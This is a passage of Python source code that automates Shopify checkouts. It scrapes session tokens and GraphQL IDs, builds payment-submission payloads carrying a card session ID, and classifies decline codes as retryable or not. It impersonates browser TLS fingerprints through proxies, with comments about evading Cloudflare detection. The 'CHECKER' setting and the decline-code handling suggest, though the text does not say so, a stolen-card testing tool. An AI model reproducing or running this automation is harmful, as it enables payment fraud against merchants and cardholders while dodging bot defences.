def _as_list(value: Any) -> List[Any]:
    return value if isinstance(value, list) else []


def _first_str(node: Any, *keys: str) -> str:
    for key in keys:
        value = node.get(key) if isinstance(node, dict) else None
        if isinstance(value, str) and value.strip():
            return value.strip()
        if isinstance(value, (int, float)) and not isinstance(value, bool):
            return str(value)
    return ""


def _regex_first(body: str, patterns: Iterable[str]) -> str:
    for pattern in patterns:
        match = re.search(pattern, body or "")
        if match:
            return match.group(1)
    return ""


def _seller_proposal(body: str) -> Dict[str, Any]:
    data = _json_obj(body) or {}
    node = _dig(data, "data", "session", "negotiate", "result", "sellerProposal")
    if isinstance(node, dict):
        return node
    node = _dig(data, "data", "submitForCompletion", "sellerProposal")
    return node if isinstance(node, dict) else {}


_STABLE_ID_RE = re.compile(
    r'"stableId"\s*:\s*"([0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})"'
)
_COMMIT_SHA_RE = re.compile(r'"(?:commitSha|buildId)"\s*:\s*"([a-f0-9]{7,40})"')
_SOURCE_TOKEN_RE = re.compile(
    r'<meta\s+name="serialized-sourceToken"\s+content="([^"]*)"'
)
_SESSION_TOKEN_META_RE = re.compile(
    r'<meta\s+name="serialized-sessionToken"\s+content="([^"]*)"'
)
_JS_ASSET_RE = re.compile(
    r'(/cdn/shopifycloud/checkout-web/assets/[A-Za-z0-9_\-/]+\.js)'
)
_SCRIPT_SRC_RE = re.compile(
    r'(?:src|href)\s*=\s*["\']([^"\']+\.js(?:\?[^"\']*)?)["\']',
    re.IGNORECASE,
)


def _unescape(body: str) -> str:
    return (body or "").replace("&quot;", '"').replace("&#34;", '"').replace("&amp;", "&")


def extract_stable_id(checkout_html: str) -> str:
    match = _STABLE_ID_RE.search(_unescape(checkout_html))
    return match.group(1) if match else ""


def extract_commit_sha(checkout_html: str) -> str:
    match = _COMMIT_SHA_RE.search(_unescape(checkout_html))
    return match.group(1) if match else ""


def extract_source_token(checkout_html: str) -> str:
    match = _SOURCE_TOKEN_RE.search(checkout_html or "")
    return _unescape(match.group(1)).strip('"') if match else ""


def extract_session_token(checkout_html: str) -> str:
    match = _SESSION_TOKEN_META_RE.search(checkout_html or "")
    if match:
        return _unescape(match.group(1)).strip('"')
    data = _json_obj(checkout_html or "")
    token = _dig(data, "sessionToken") if data else None
    if isinstance(token, str):
        return token
    return _regex_first(_unescape(checkout_html), (r'"sessionToken"\s*:\s*"([^"]+)"',))


def extract_identification_signature(checkout_html: str) -> str:
    return _regex_first(
        _unescape(checkout_html),
        (r'checkoutCardsinkCallerIdentificationSignature":"([^"]+)"',
         r'"checkoutCardsinkCallerIdentificationSignature"\s*:\s*"([^"]+)"'),
    )


def extract_currency_from_checkout(checkout_html: str) -> str:
    return _regex_first(
        _unescape(checkout_html),
        (r'"presentmentCurrency"\s*:\s*"([A-Z]{3})"',
         r'"currencyCode"\s*:\s*"([A-Z]{3})"',
         r'"currency"\s*:\s*"([A-Z]{3})"',
         r'<meta\s+property="og:price:currency"\s+content="([A-Z]{3})"'),
    )


def extract_all_checkout_js_urls(checkout_html: str, shop_url: str) -> List[str]:
    body = checkout_html or ""
    if not body:
        return []

    seen: set = set()
    out: List[str] = []

    def _add(raw: str) -> None:
        raw = (raw or "").strip()
        if not raw:
            return
        if raw.startswith("//"):
            raw = "https:" + raw
        elif raw.startswith("/"):
            raw = shop_url.rstrip("/") + raw
        elif not raw.startswith(("http://", "https://")):
            return
        if raw in seen:
            return
        seen.add(raw)
        out.append(raw)

    for asset in _JS_ASSET_RE.findall(body):
        _add(asset)

    candidates = _SCRIPT_SRC_RE.findall(body)
    preferred = [c for c in candidates if "checkout" in c.lower() or "/assets/" in c]
    for url in (preferred or candidates):
        _add(url)
        if len(out) >= MAX_JS_BUNDLES * 2:
            break

    return out


_PROPOSAL_PATTERNS = (
    r'id:\s*"(' + _ID_HEX + r')"\s*,\s*type:\s*"query"\s*,\s*name:\s*"Proposal"',
    r'"Proposal"\s*:\s*"(' + _ID_HEX + r')"',
    r'name:\s*"Proposal"[^}]{0,200}?id:\s*"(' + _ID_HEX + r')"',
    r'id:\s*"(' + _ID_HEX + r')"[^}]{0,200}?name:\s*"Proposal"',
)
_SUBMIT_PATTERNS = (
    r'id:\s*"(' + _ID_HEX + r')"\s*,\s*type:\s*"mutation"\s*,\s*name:\s*"SubmitForCompletion"',
    r'"SubmitForCompletion"\s*:\s*"(' + _ID_HEX + r')"',
    r'name:\s*"SubmitForCompletion"[^}]{0,200}?id:\s*"(' + _ID_HEX + r')"',
    r'id:\s*"(' + _ID_HEX + r')"[^}]{0,200}?name:\s*"SubmitForCompletion"',
)
_POLL_PATTERNS = (
    r'id:\s*"(' + _ID_HEX + r')"\s*,\s*type:\s*"query"\s*,\s*name:\s*"PollForReceipt"',
    r'"PollForReceipt"\s*:\s*"(' + _ID_HEX + r')"',
    r'name:\s*"PollForReceipt"[^}]{0,200}?id:\s*"(' + _ID_HEX + r')"',
    r'id:\s*"(' + _ID_HEX + r')"[^}]{0,200}?name:\s*"PollForReceipt"',
)


def _first_match(body: str, patterns: Tuple[str, ...]) -> str:
    for pattern in patterns:
        match = re.search(pattern, body or "")
        if match:
            return match.group(1)
    return ""


def extract_ids_from_js(js_body: str) -> Tuple[str, str, str]:
    if not js_body:
        return "", "", ""
    return (
        _first_match(js_body, _PROPOSAL_PATTERNS),
        _first_match(js_body, _SUBMIT_PATTERNS),
        _first_match(js_body, _POLL_PATTERNS),
    )


def extract_queue_token(body: str) -> str:
    data = _json_obj(body) or {}
    token = _dig(data, "data", "session", "negotiate", "result", "queueToken")
    if isinstance(token, str) and token:
        return token
    token = data.get("queueToken")
    if isinstance(token, str) and token:
        return token
    return _regex_first(body, (r'"queueToken"\s*:\s*"([^"]+)"',))


def extract_is_shipping_required(body: str) -> bool:
    seller = _seller_proposal(body)
    value = seller.get("isShippingRequired")
    return True if value is None else bool(value)


def extract_delivery_handle(body: str) -> str:
    seller = _seller_proposal(body)
    delivery = seller.get("delivery") if isinstance(seller, dict) else None
    for line in _as_list(_dig(delivery, "deliveryLines")):
        if not isinstance(line, dict):
            continue
        strategy = line.get("selectedDeliveryStrategy") or {}
        for key in ("handle", "signedHandle"):
            value = strategy.get(key)
            if isinstance(value, str) and len(value) >= 15:
                return value
        value = _dig(strategy, "deliveryStrategyByHandle", "handle")
        if isinstance(value, str) and len(value) >= 15:
            return value
        value = line.get("deliveryHandle")
        if isinstance(value, str) and len(value) >= 15:
            return value

    for expectation in _as_list(_dig(seller, "deliveryExpectations", "deliveryExpectations")):
        if isinstance(expectation, dict):
            value = expectation.get("signedHandle") or expectation.get("handle")
            if isinstance(value, str) and len(value) >= 15:
                return value

    return _regex_first(body, (
        r'"selectedDeliveryStrategy"\s*:\s*\{\s*"handle"\s*:\s*"([^"]{15,})"',
        r'"selectedDeliveryStrategy"\s*:\s*\{[^{}]*?"handle"\s*:\s*"([^"]{15,})"',
        r'"deliveryStrategyByHandle"\s*:\s*\{\s*"handle"\s*:\s*"([^"]{15,})"',
        r'"deliveryHandle"\s*:\s*"([^"]{15,})"',
    ))


def extract_signed_handles(body: str) -> List[str]:
    seller = _seller_proposal(body)
    expectations = seller.get("deliveryExpectations") or {}
    if not isinstance(expectations, dict):
        return []
    if expectations.get("__typename") in (
        "UnfilledDeliveryExpectationTerms",
        "UnavailableTerms",
        "PendingTerms",
    ):
        return []
    handles = [
        item.get("signedHandle")
        for item in _as_list(expectations.get("deliveryExpectations"))
        if isinstance(item, dict) and item.get("signedHandle")
    ]
    return [h for h in handles if isinstance(h, str)]


def _money_amount(node: Any) -> str:
    if not isinstance(node, dict):
        return ""
    amount = _dig(node, "value", "amount")
    if isinstance(amount, str) and amount:
        return amount
    amount = node.get("amount")
    return amount if isinstance(amount, str) else ""


def _money_near(body: str, key: str) -> str:
    """First money amount that follows ``key`` in a raw JSON body.

    Used on rejected submits: Shopify returns the new tax/total in a shape that
    is not always the same tree, so reading the nearest amount is the only
    stable way to accept the new figure instead of resubmitting a stale one.
    """
    pattern = rf'"{re.escape(key)}"\s*:'
    for match in re.finditer(pattern, body or ""):
        window = body[match.end():match.end() + 400]
        amount = _regex_first(window, (
            r'"amount"\s*:\s*"([\d.]+)"',
            r'"amount"\s*:\s*\{\s*"amount"\s*:\s*"([\d.]+)"',
        ))
        if amount:
            return amount
    return ""


def extract_shipping_amount(body: str) -> str:
    seller = _seller_proposal(body)
    for line in _as_list(_dig(seller, "delivery", "deliveryLines")):
        if isinstance(line, dict):
            amount = _money_amount(line.get("shippingAmount"))
            if amount:
                return amount
    amount = _regex_first(body, (
        r'"deliveryStrategyBreakdown"\s*:\s*\[\s*\{\s*"amount"\s*:\s*\{\s*"value"\s*:\s*\{\s*"amount"\s*:\s*"([^"]+)"',
    ))
    return amount


def extract_checkout_total(body: str) -> str:
    seller = _seller_proposal(body)
    for key in ("checkoutTotal", "total", "runningTotal"):
        amount = _money_amount(seller.get(key))
        if amount:
            return amount

    data = _json_obj(body) or {}
    for path in (
        ("data", "session", "negotiate", "result", "sellerProposal", "checkoutTotal"),
        ("data", "submitForCompletion", "sellerProposal", "checkoutTotal"),
    ):
        amount = _money_amount(_dig(data, *path))
        if amount:
            return amount
    return _regex_first(body, (
        r'"checkoutTotal"\s*:\s*\{\s*"value"\s*:\s*\{\s*"amount"\s*:\s*"([^"}]+)"',
    ))


def extract_tax_amount(body: str) -> str:
    seller = _seller_proposal(body)
    amount = _money_amount(_dig(seller, "tax", "totalTaxAmount"))
    return amount or "0.0"


def extract_tax_from_rejected(body: str) -> str:
    amount = extract_tax_amount(body)
    if amount and amount != "0.0":
        return amount
    return _money_near(body, "totalTaxAmount") or _money_near(body, "taxAmount") or amount


def extract_total_from_rejected(body: str) -> str:
    amount = extract_checkout_total(body)
    if amount:
        return amount
    return _money_near(body, "checkoutTotal") or _money_near(body, "totalAmount") or amount


def extract_payment_gateways(body: str) -> List[Dict[str, str]]:
    seller = _seller_proposal(body)
    lines = _as_list(_dig(seller, "payment", "availablePaymentLines"))
    out: List[Dict[str, str]] = []
    seen: set = set()
    for line in lines:
        method = _dig(line, "paymentMethod") if isinstance(line, dict) else None
        if not isinstance(method, dict) or not method:
            continue
        entry = {
            "typename": _first_str(method, "__typename"),
            "name": _first_str(method, "name"),
            "display": _first_str(method, "extensibilityDisplayName", "displayName", "name"),
            "id": _first_str(method, "paymentMethodIdentifier"),
        }
        key = (entry["typename"], entry["name"], entry["id"])
        if key in seen:
            continue
        seen.add(key)
        out.append(entry)
    return out


_GATEWAY_NOISE = frozenset({
    "payments", "payment", "payment methods", "gift card", "gift cards",
    "shop pay", "shopify", "true", "false", "null",
})

_GATEWAY_HTML_PATTERNS = (
    r'"extensibilityDisplayName"\s*:\s*"([^"]{1,80})"',
    r'"extensibilityDisplayName":\\?"([^"\\]{1,80})',
    r'"displayName"\s*:\s*"([^"]{1,80})"',
    r'"name"\s*:\s*"([^"]{1,80})"\s*,\s*"__typename"\s*:\s*"Payment',
)


def gateway_from_checkout_html(html: str) -> str:
    """Best-effort gateway label from the checkout HTML (pre-proposal)."""
    if not html:
        return ""
    body = _unescape(html).replace('\\"', '"')
    for pattern in _GATEWAY_HTML_PATTERNS:
        value = _regex_first(body, (pattern,))
        value = _clean_text(value, 80)
        if value and value.lower() not in _GATEWAY_NOISE:
            return value
    return ""


def pick_gateway(proposal_body: str) -> str:
    """Real provider name from the seller proposal (e.g. ``Shopify Payments``)."""
    gateways = extract_payment_gateways(proposal_body)
    for entry in gateways:
        typename = (entry.get("typename") or "").lower()
        if "giftcard" in typename or "redeemable" in typename:
            continue
        display = _clean_text(entry.get("display") or entry.get("name") or "", 80)
        if display:
            return display
    for entry in gateways:
        display = _clean_text(entry.get("display") or entry.get("name") or "", 80)
        if display:
            return display
    return ""


def extract_receipt_id(body: str) -> str:
    data = _json_obj(body)
    if data:
        node = _dig(data, "data", "submitForCompletion", "receipt")
        if isinstance(node, dict):
            value = node.get("id")
            if isinstance(value, str) and value:
                return value
    return _regex_first(body, (r'"id"\s*:\s*"(gid://shopify/\w+Receipt/[A-Za-z0-9]+)"',))


def extract_receipt_session_token(body: str) -> str:
    data = _json_obj(body) or {}
    node = _dig(data, "data", "submitForCompletion", "receipt")
    if isinstance(node, dict):
        value = node.get("sessionToken")
        if isinstance(value, str) and value:
            return value
    return _regex_first(body, (r'"sessionToken"\s*:\s*"([^"]+)"',))


def extract_receipt_url(body: str, shop_url: str = "") -> str:
    data = _json_obj(body)
    node = _dig(data, "data", "receipt") if data else None
    if isinstance(node, dict):
        for key in ("confirmationPageUrl", "thankYouUrl", "receiptUrl"):
            value = node.get(key)
            if isinstance(value, str) and value.startswith("http"):
                return value
        value = _dig(node, "confirmationPage", "url")
        if isinstance(value, str) and value.startswith("http"):
            return value
        order = node.get("order") if isinstance(node.get("order"), dict) else {}
        for key in ("confirmationPageUrl", "orderStatusPageUrl", "orderStatusUrl",
                    "order_status_url"):
            value = order.get(key)
            if isinstance(value, str) and value.startswith("http"):
                return value
        receipt_id = node.get("id")
        if isinstance(receipt_id, str) and "/" in receipt_id and shop_url:
            number = receipt_id.rstrip("/").split("/")[-1]
            if number.isdigit():
                return f"{shop_url.rstrip('/')}/orders/{number}"

    return _regex_first(body, (
        r'"confirmationPage"\s*:\s*\{[^}]*"url"\s*:\s*"(https?://[^"]+)"',
        r'"confirmationPageUrl"\s*:\s*"(https?://[^"]+)"',
        r'"orderStatusPageUrl"\s*:\s*"(https?://[^"]+)"',
        r'"orderStatusUrl"\s*:\s*"(https?://[^"]+)"',
        r'"order_status_url"\s*:\s*"(https?://[^"]+)"',
        r'"thankYouUrl"\s*:\s*"(https?://[^"]+)"',
        r'"receiptUrl"\s*:\s*"(https?://[^"]+)"',
    ))


@dataclass(frozen=True)
class ErrorInfo:
    code: str = ""
    message: str = ""
    label: str = ""
    kind: str = "unknown"
    receipt_type: str = ""
    retryable: bool = False
    raw: str = ""

    @property
    def best_message(self) -> str:
        return self.message or self.code or self.label


def _error_list_code(node: Any) -> Tuple[str, str, bool]:
    for entry in _as_list(node):
        if not isinstance(entry, dict):
            continue
        code = _first_str(entry, "code", "errorCode")
        message = _first_str(entry, "message", "nonLocalizedMessage",
                             "localizedMessage", "reason")
        actionable = bool(entry.get("actionable") or entry.get("canRetry")
                          or entry.get("retryable"))
        if code or message:
            return code, message, actionable
    return "", "", False


_NON_ERROR_CODES = frozenset({
    "USD", "EUR", "GBP", "CAD", "AUD", "JPY", "CNY", "INR", "BRL", "MXN",
    "AED", "SAR", "SEK", "NOK", "DKK", "PLN", "CHF", "NZD", "SGD", "HKD",
    "US", "CA", "GB", "DE", "FR", "AE", "SA", "EG", "IT", "ES", "NL", "JP",
    "POST", "GET", "HTTP", "HTTPS", "JSON", "HTML",
})


def _plausible_code(code: str) -> bool:
    cleaned = (code or "").strip().upper()
    return bool(cleaned) and cleaned not in _NON_ERROR_CODES


def _extract_error_from_receipt(body: str) -> ErrorInfo:
    data = _json_obj(body) or {}
    receipt = _dig(data, "data", "receipt")
    receipt = receipt if isinstance(receipt, dict) else {}

    code, message, actionable = _error_list_code(receipt.get("errors"))

    if not code:
        single = receipt.get("error")
        if isinstance(single, dict):
            code = _first_str(single, "code", "errorCode")
            message = message or _first_str(single, "message", "nonLocalizedMessage",
                                            "localizedMessage")
    if not code:
        order = receipt.get("order") if isinstance(receipt.get("order"), dict) else {}
        code, order_message, order_actionable = _error_list_code(order.get("errors"))
        message = message or order_message
        actionable = actionable or order_actionable
    if not code:
        perr = receipt.get("processingError")
        if isinstance(perr, dict):
            code = _first_str(perr, "code", "errorCode")
            message = message or _first_str(perr, "message")
    if not code:
        code = _first_str(receipt, "errorCode", "failureCode", "declineCode",
                          "declineReason", "statusCode", "paymentDeclineCode")
    if not code:
        for key in ("payment", "paymentMethod", "gatewayResponse"):
            nested = receipt.get(key)
            if isinstance(nested, dict):
                code = _first_str(nested, "declineCode", "errorCode", "code")
                if code:
                    break

    if not code:
        code = _regex_first(body, (
            r'"code"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
            r'"errorCode"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
            r'"declineCode"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
            r'"failureCode"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
        ))
        if not _plausible_code(code):
            code = ""
    if not message:
        message = _regex_first(body, (
            r'"nonLocalizedMessage"\s*:\s*"([^"]+)"',
            r'"localizedMessage"\s*:\s*"([^"]+)"',
            r'"message"\s*:\s*"([^"]+)"',
            r'"reason"\s*:\s*"([^"]+)"',
        ))

    receipt_type = _first_str(receipt, "__typename", "type")
    if not receipt_type:
        receipt_type = _regex_first(body, (r'"__typename"\s*:\s*"(\w+Receipt)"',))

    kind, label = classify_code(code)
    return ErrorInfo(
        code=code,
        message=_clean_text(message, 300),
        label=label,
        kind=kind,
        receipt_type=receipt_type,
        retryable=actionable or label in RETRYABLE_CODES,
        raw=(body or "")[:400],
    )


def _extract_error_from_submit(body: str) -> ErrorInfo:
    data = _json_obj(body) or {}
    node = _dig(data, "data", "submitForCompletion")
    node = node if isinstance(node, dict) else {}

    # A rejected submit normally arrives as a receipt (FailedReceipt) inside
    # submitForCompletion, so read that shape first, then the top-level errors.
    receipt = node.get("receipt") if isinstance(node.get("receipt"), dict) else {}
    code, message, actionable = _error_list_code(receipt.get("errors"))
    if not code:
        perr = receipt.get("processingError")
        if isinstance(perr, dict):
            code = _first_str(perr, "code", "errorCode")
            message = message or _first_str(perr, "message")
    if not code:
        code, message, actionable = _error_list_code(node.get("errors"))
    if not code:
        code = _first_str(node, "errorCode", "failureCode", "declineCode",
                          "declineReason", "statusCode")
    if not code:
        code = _regex_first(body, (
            r'"code"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
            r'"errorCode"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
            r'"declineCode"\s*:\s*"([A-Z][A-Z0-9_]{1,60})"',
        ))
        if not _plausible_code(code):
            code = ""
    if not message:
        message = _regex_first(body, (
            r'"nonLocalizedMessage"\s*:\s*"([^"]+)"',
            r'"localizedMessage"\s*:\s*"([^"]+)"',
            r'"message"\s*:\s*"([^"]+)"',
            r'"reason"\s*:\s*"([^"]+)"',
        ))

    kind, label = classify_code(code)
    return ErrorInfo(
        code=code,
        message=_clean_text(message, 300),
        label=label,
        kind=kind,
        retryable=actionable or label in RETRYABLE_CODES,
        raw=(body or "")[:400],
    )


def _variant_reference(variant_id: str) -> Dict[str, Any]:
    return {
        "id": f"gid://shopify/ProductVariantMerchandise/{variant_id}",
        "variantId": f"gid://shopify/ProductVariant/{variant_id}",
        "properties": [],
        "sellingPlanId": None,
        "sellingPlanDigest": None,
    }


def _merchandise_block(stable_id: str, variant_id: str) -> Dict[str, Any]:
    return {
        "merchandiseLines": [{
            "stableId": stable_id,
            "merchandise": {"productVariantReference": _variant_reference(variant_id)},
            "quantity": {"items": {"value": 1}},
            "expectedTotalPrice": {"any": True},
            "lineComponentsSource": None,
            "lineComponents": [],
        }]
    }


def _partial_address(address: Optional[Address], country: str) -> Dict[str, Any]:
    if address is None:
        return {
            "address1": "",
            "city": "",
            "countryCode": country,
            "lastName": "",
            "phone": "",
            "oneTimeUse": False,
        }
    return {
        "address1": address.address1,
        "address2": address.address2,
        "city": address.city,
        "countryCode": address.country_code,
        "postalCode": address.postal_code,
        "firstName": address.first_name,
        "lastName": address.last_name,
        "zoneCode": address.zone_code,
        "phone": address.phone,
        "oneTimeUse": False,
    }


def _billing_address(address: Optional[Address], country: str) -> Dict[str, Any]:
    street = _partial_address(address, country)
    street.pop("oneTimeUse", None)
    return street


def _street_address(address: Address) -> Dict[str, str]:
    return {
        "address1": address.address1,
        "address2": address.address2,
        "city": address.city,
        "countryCode": address.country_code,
        "postalCode": address.postal_code,
        "firstName": address.first_name,
        "lastName": address.last_name,
        "zoneCode": address.zone_code,
        "phone": address.phone,
    }


def _taxes_block(amount: Optional[str], currency: str) -> Dict[str, Any]:
    if amount is None:
        total: Dict[str, Any] = {"any": True}
    else:
        total = {"value": {"amount": amount, "currencyCode": currency}}
    return {
        "proposedAllocations": None,
        "proposedTotalAmount": total,
        "proposedTotalIncludedAmount": None,
        "proposedMixedStateTotalAmount": None,
        "proposedExemptions": [],
    }


def _buyer_identity(country: str, currency: str, email: Optional[str],
                    email_changed: bool) -> Dict[str, Any]:
    identity: Dict[str, Any] = {
        "customer": {"presentmentCurrency": currency, "countryCode": country},
        "phoneCountryCode": country,
        "marketingConsent": [],
        "shopPayOptInPhone": {"countryCode": country},
        "rememberMe": False,
    }
    if email is not None:
        identity["email"] = email
        identity["emailChanged"] = email_changed
    return identity


def _script_fingerprint() -> Dict[str, Any]:
    return {
        "signature": None,
        "signatureUuid": None,
        "lineItemScriptChanges": [],
        "paymentScriptChanges": [],
        "shippingScriptChanges": [],
    }


def build_proposal_payload(
    *,
    session_token: str,
    queue_token: Optional[str],
    stable_id: str,
    variant_id: str,
    variant_price: str,
    proposal_id: str,
    currency: str,
    country: str,
    email: Optional[str] = None,
    email_changed: bool = False,
    address: Optional[Address] = None,
) -> Dict[str, Any]:
    return {
        "variables": {
            "sessionInput": {"sessionToken": session_token},
            "queueToken": queue_token,
            "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
            "delivery": {
                "deliveryLines": [{
                    "destination": {"partialStreetAddress": _partial_address(address, country)},
                    "selectedDeliveryStrategy": {
                        "deliveryStrategyMatchingConditions": {
                            "estimatedTimeInTransit": {"any": True},
                            "shipments": {"any": True},
                        },
                        "options": {},
                    },
                    "targetMerchandiseLines": {
                        "lines": [{"stableId": stable_id}],
                    },
                    "deliveryMethodTypes": ["SHIPPING"],
                    "expectedTotalPrice": {
                        "value": {"amount": variant_price, "currencyCode": currency},
                    },
                    "destinationChanged": False,
                }],
                "noDeliveryRequired": [],
                "useProgressiveRates": False,
                "prefetchShippingRatesStrategy": None,
                "supportsSplitShipping": True,
            },
            "deliveryExpectations": {"deliveryExpectationLines": []},
            "merchandise": _merchandise_block(stable_id, variant_id),
            "memberships": {"memberships": []},
            "payment": {
                "totalAmount": {"any": True},
                "paymentLines": [],
                "billingAddress": {"streetAddress": _billing_address(address, country)},
            },
            "buyerIdentity": _buyer_identity(country, currency, email, email_changed),
            "tip": {"tipLines": []},
            "poNumber": None,
            "taxes": _taxes_block(None, currency),
            "note": {"message": None, "customAttributes": []},
            "localizationExtension": {"fields": []},
            "nonNegotiableTerms": None,
            "scriptFingerprint": _script_fingerprint(),
            "optionalDuties": {"buyerRefusesDuties": False},
            "cartMetafields": [],
        },
        "operationName": "Proposal",
        **({"id": proposal_id} if proposal_id else {}),
    }


def build_submit_payload(
    *,
    session_token: str,
    queue_token: str,
    stable_id: str,
    variant_id: str,
    submit_id: str,
    address: Address,
    email: str,
    currency: str,
    country: str,
    delivery_handle: str,
    signed_handles: Sequence[str],
    total_amount: str,
    tax_amount: str,
    pci_session_id: str,
    attempt_token: str,
    checkout_url: str,
    is_digital: bool,
) -> Dict[str, Any]:
    line_reference = {"lines": [{"stableId": stable_id}]}

    if is_digital:
        delivery_lines = [{
            "selectedDeliveryStrategy": {
                "deliveryStrategyMatchingConditions": {
                    "estimatedTimeInTransit": {"any": True},
                    "shipments": {"any": True},
                },
                "options": {},
            },
            "targetMerchandiseLines": line_reference,
            "deliveryMethodTypes": ["NONE"],
            "expectedTotalPrice": {"any": True},
            "destinationChanged": True,
        }]
        delivery_expectations: List[Dict[str, str]] = []
        total_block: Dict[str, Any] = {"any": True}
    else:
        delivery_lines = [{
            "destination": {"streetAddress": _street_address(address)},
            "selectedDeliveryStrategy": {
                "deliveryStrategyByHandle": {
                    "handle": delivery_handle,
                    "customDeliveryRate": False,
                },
                "options": {},
            },
            "targetMerchandiseLines": line_reference,
            "deliveryMethodTypes": ["SHIPPING"],
            "expectedTotalPrice": {"any": True},
            "destinationChanged": False,
        }]
        delivery_expectations = [{"signedHandle": handle} for handle in signed_handles]
        total_block = {"value": {"amount": total_amount, "currencyCode": currency}}

    money_block = {"value": {"amount": total_amount, "currencyCode": currency}}

    return {
        "variables": {
            "input": {
                "sessionInput": {"sessionToken": session_token},
                "queueToken": queue_token,
                "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                "delivery": {
                    "deliveryLines": delivery_lines,
                    "noDeliveryRequired": [],
                    "useProgressiveRates": False,
                    "prefetchShippingRatesStrategy": None,
                    "supportsSplitShipping": True,
                },
                "deliveryExpectations": {"deliveryExpectationLines": delivery_expectations},
                "merchandise": _merchandise_block(stable_id, variant_id),
                "memberships": {"memberships": []},
                "payment": {
                    "totalAmount": total_block,
                    "paymentLines": [{
                        "paymentMethod": {
                            "directPaymentMethod": {
                                "sessionId": pci_session_id,
                                "billingAddress": {"streetAddress": _street_address(address)},
                                "cardSource": None,
                            },
                            "giftCardPaymentMethod": None,
                            "redeemablePaymentMethod": None,
                            "walletPaymentMethod": None,
                            "walletsPlatformPaymentMethod": None,
                            "localPaymentMethod": None,
                            "paymentOnDeliveryMethod": None,
                            "paymentOnDeliveryMethod2": None,
                            "manualPaymentMethod": None,
                            "customPaymentMethod": None,
                            "offsitePaymentMethod": None,
                            "customOnsitePaymentMethod": None,
                            "deferredPaymentMethod": None,
                            "customerCreditCardPaymentMethod": None,
                            "paypalBillingAgreementPaymentMethod": None,
                            "remotePaymentInstrument": None,
                        },
                        "amount": money_block,
                    }],
                    "billingAddress": {"streetAddress": _street_address(address)},
                },
                "buyerIdentity": _buyer_identity(country, currency, email, False),
                "tip": {"tipLines": []},
                "poNumber": None,
                "taxes": _taxes_block(tax_amount, currency),
                "note": {"message": None, "customAttributes": []},
                "localizationExtension": {"fields": []},
                "nonNegotiableTerms": None,
                "scriptFingerprint": _script_fingerprint(),
                "optionalDuties": {"buyerRefusesDuties": False},
                "cartMetafields": [],
            },
            "attemptToken": attempt_token,
            "metafields": [],
            "analytics": {"requestUrl": checkout_url, "pageId": _page_id()},
        },
        "operationName": "SubmitForCompletion",
        **({"id": submit_id} if submit_id else {}),
    }


def _page_id() -> str:
    return f"{random.getrandbits(64):016x}"


def _attempt_token(checkout_token: str) -> str:
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    return f"{checkout_token}-{''.join(random.choice(alphabet) for _ in range(10))}"


_NAV_HEADERS = {
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7",
    "Accept-Language": "en-US,en;q=0.9",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-User": "?1",
    "Cache-Control": "max-age=0",
    "Priority": "u=0, i",
}


class AsyncTLSClient:
    def __init__(self, proxy_url: str = "", browser: Optional[str] = None,
                 timeout: Optional[Tuple[float, float]] = None):
        self.proxy_url = proxy_url
        self.browser = browser or DEFAULT_BROWSER
        self.timeout = timeout or (CONNECT_TIMEOUT, READ_TIMEOUT)
        self._session: Optional[AsyncSession] = None
        self._apply_profile()

    def _apply_profile(self) -> None:
        profile = BROWSER_MAP.get(self.browser) or BROWSER_MAP[DEFAULT_BROWSER]
        self.user_agent: str = profile["ua"]
        self.sec_ch_ua: str = profile["sec_ch_ua"]
        self.sec_ch_ua_full: str = profile["full_ver"]
        self.platform: str = profile["platform"]
        # Safari/Firefox send no client hints; sending Chromium hints from a
        # Firefox UA is a fingerprint mismatch Cloudflare flags instantly.
        self.ch_ua_enabled: bool = bool(profile["sec_ch_ua"])

    def _build(self) -> AsyncSession:
        session = AsyncSession(
            impersonate=self.browser if self.browser in BROWSER_MAP else DEFAULT_BROWSER,
            timeout=self.timeout,
            curl_options={
                CurlOpt.CONNECTTIMEOUT: int(CONNECT_TIMEOUT),
                CurlOpt.TIMEOUT: int(CHECKOUT_DEADLINE),
                CurlOpt.LOW_SPEED_LIMIT: 1,
                CurlOpt.LOW_SPEED_TIME: 30,
                # Verify TLS by default. Set CHECKER_VERIFY_SSL=0 to relax for
                # transparent proxies that terminate TLS with a private CA.
                CurlOpt.SSL_VERIFYPEER: 0 if _env_str("CHECKER_VERIFY_SSL", "1") == "0" else 1,
                CurlOpt.SSL_VERIFYHOST: 0 if _env_str("CHECKER_VERIFY_SSL", "1") == "0" else 2,
            },
        )
        session.headers.update({
            **_NAV_HEADERS,
            "User-Agent": self.user_agent,
            **self.fingerprint_headers(),
        })
        if self.proxy_url:
            session.proxies = {"http": self.proxy_url, "https": self.proxy_url}
        return session

    @property
    def session(self) -> AsyncSession:
        if self._session is None:
            self._session = self._build()
        return self._session

    async def __aenter__(self) -> "AsyncTLSClient":
        self._session = self._build()
        return self

    async def __aexit__(self, *_exc: Any) -> None:
        await self.close()

    async def close(self) -> None:
        session, self._session = self._session, None
        if session is not None:
            try:
                await session.close()
            except Exception:
                pass

    async def reset(self, browser: Optional[str] = None) -> None:
        await self.close()
        if browser:
            self.browser = browser
        self._apply_profile()

    async def get(self, url: str, **kwargs: Any) -> Any:
        kwargs.setdefault("timeout", self.timeout)
        return await self.session.get(url, **kwargs)

    async def post(self, url: str, **kwargs: Any) -> Any:
        kwargs.setdefault("timeout", self.timeout)
        return await self.session.post(url, **kwargs)

    async def get_json(self, url: str, **kwargs: Any) -> Any:
        """GET with JSON negotiation headers (products.json, GraphQL, PCI)."""
        headers = {
            "accept": "application/json, text/plain, */*",
            "accept-language": "en-US,en;q=0.9",
            "priority": "u=1, i",
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
